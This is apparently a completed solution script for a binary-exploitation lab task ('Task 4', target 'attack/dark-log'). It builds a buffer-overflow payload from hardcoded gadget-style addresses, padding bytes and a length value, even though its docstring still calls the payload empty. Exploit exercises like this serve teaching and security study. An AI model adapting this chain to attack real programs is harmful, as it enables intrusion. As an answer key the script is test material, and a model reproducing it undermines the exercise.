#!/usr/bin/env python3
"""Task 4: build the payload for attack/dark-log.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys

payload = (0x40189a).to_bytes(8, "little") + (0).to_bytes(8, "little") + (1).to_bytes(8, "little") + (0x601e10).to_bytes(8, "little") + (4).to_bytes(8, "little") + (0).to_bytes(8, "little") + (0).to_bytes(8, "little") + (0x401886).to_bytes(8, "little") + b"B" * 56 + (0x401677).to_bytes(8, "little") + b"A" * 128 + (0xa8).to_bytes(4, "little") + b"\n"

sys.stdout.buffer.write(payload)
